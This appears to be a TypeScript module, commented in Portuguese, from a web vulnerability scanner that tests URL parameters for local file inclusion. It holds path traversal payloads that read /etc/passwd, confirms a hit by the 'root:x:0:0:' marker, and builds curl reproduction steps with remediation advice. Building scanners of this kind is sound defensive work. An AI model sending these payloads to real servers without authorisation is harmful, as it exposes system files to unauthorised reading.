import { registrarCoverage } from "../../graph"
import { montarReproducao } from "../../repro"
import type { Contexto } from "../../pipeline"
import {
  criarAchado,
  limitar,
  primeiroParametro,
  trechoResposta,
  urlsComParametros,
  type Buscar,
} from "../comum"

const MAX_LFI = 10
// O caminho absoluto é o que funciona quando o include relativo passa pelo
// include_path do PHP (caso do DVWA). Os relativos ficam como fallback.
const PAYLOADS_LFI = ["/etc/passwd", "../../../../etc/passwd", "..%2f..%2f..%2f..%2fetc%2fpasswd"]

/** Parâmetro com cara de inclusão de arquivo entra primeiro na fila. */
const PARAMETRO_ARQUIVO = /page|file|path|include|doc|template|load|read/i

function urlPrioritaria(url: string): boolean {
  const nome = primeiroParametro(url)
  return nome ? PARAMETRO_ARQUIVO.test(nome) : false
}

/** Troca o valor do parâmetro (não duplica: PHP costuma manter o primeiro). */
function urlComParametroTrocado(url: string, nome: string, valorBruto: string): string {
  const [base, hash] = url.split("#")
  const indice = base.indexOf("?")
  if (indice < 0) return `${base}?${encodeURIComponent(nome)}=${valorBruto}`

  const caminho = base.slice(0, indice)
  let trocado = false
  const pares = base
    .slice(indice + 1)
    .split("&")
    .map((par) => {
      const chave = par.split("=")[0]
      try {
        if (decodeURIComponent(chave) === nome) {
          trocado = true
          return `${encodeURIComponent(nome)}=${valorBruto}`
        }
      } catch {
        // Chave malformada: mantém como veio.
      }
      return par
    })
  if (!trocado) pares.push(`${encodeURIComponent(nome)}=${valorBruto}`)

  return `${caminho}?${pares.join("&")}${hash ? `#${hash}` : ""}`
}

export async function checkLfi(ctx: Contexto, buscar: Buscar): Promise<void> {
  const candidatos = limitar(
    [...urlsComParametros(ctx)].sort(
      (a, b) => Number(urlPrioritaria(b)) - Number(urlPrioritaria(a)) || a.localeCompare(b)
    ),
    MAX_LFI
  )
  if (candidatos.length === 0) {
    await registrarCoverage(ctx.scanId, "lfi", "skipped", "Nenhuma URL com parâmetro.")
    return
  }

  let achados = 0

  for (const url of candidatos) {
    const nome = primeiroParametro(url)
    if (!nome) continue

    for (const payload of PAYLOADS_LFI) {
      const alvo = urlComParametroTrocado(url, nome, payload)
      const resposta = await buscar(alvo)
      if (!resposta || !resposta.body.includes("root:x:0:0:")) continue

      achados += 1
      await criarAchado(
        ctx,
        {
          title: `LFI confirmada no parâmetro ${nome} de ${url}`,
          severity: "HIGH",
          tool: "checks",
          cwe: "CWE-22",
          url,
          asset: ctx.alvo,
          description: `O parâmetro ${nome} permitiu ler /etc/passwd (marcador root:x:0:0:).`,
          evidence: resposta.body.slice(0, 1_200),
          reproduction: montarReproducao([
            `Envie o traversal:\n   curl -s "${alvo}"`,
            "Confirme o marcador root:x:0:0: na resposta.",
            "Não leia outros arquivos: registre a prova mínima.",
          ]),
          remediation:
            "Não use entrada do usuário em caminho de arquivo; normalize, valide e use allowlist de nomes.",
          raw: { url, nome, payload },
        },
        trechoResposta(resposta)
      )
      break
    }
  }

  await registrarCoverage(
    ctx.scanId,
    "lfi",
    achados > 0 ? "tested" : "clean",
    `${candidatos.length} URL(s); ${achados} LFI confirmada(s).`
  )
}
